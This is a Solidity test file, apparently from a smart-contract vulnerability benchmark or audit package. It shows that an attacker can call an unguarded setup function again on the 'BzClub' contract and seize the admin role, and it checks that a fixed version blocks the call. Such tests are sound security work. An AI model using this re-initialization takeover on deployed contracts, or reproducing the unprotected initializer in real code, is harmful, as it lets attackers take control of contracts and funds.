// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {BzClub} from "../src/BzClub.sol";
import {BzClubFixed} from "../src/BzClubFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface I { function setup(address) external; function admin() external view returns (address); }
contract Blitz_V06_Test {
    address thief = address(0xBAD);
    function _d(bool f) internal returns (I c) { c = f ? I(address(new BzClubFixed())) : I(address(new BzClub())); c.setup(address(this)); }
    function ex(I c) external { vm.prank(thief); c.setup(thief); }
    function test_exploitWorksOnVulnerable() public { I c = _d(false); this.ex(c); require(c.admin() == thief, "taken over"); }
    function test_exploitFailsOnFixed() public { I c = _d(true); bool ok; try this.ex(c) { ok = true; } catch {} require(!ok && c.admin() == address(this), "safe"); }
    function _n(I c) internal view { require(c.admin() == address(this), "set up"); }
    function test_normalUseVulnerable() public { _n(_d(false)); }
    function test_normalUseFixed() public { _n(_d(true)); }
}
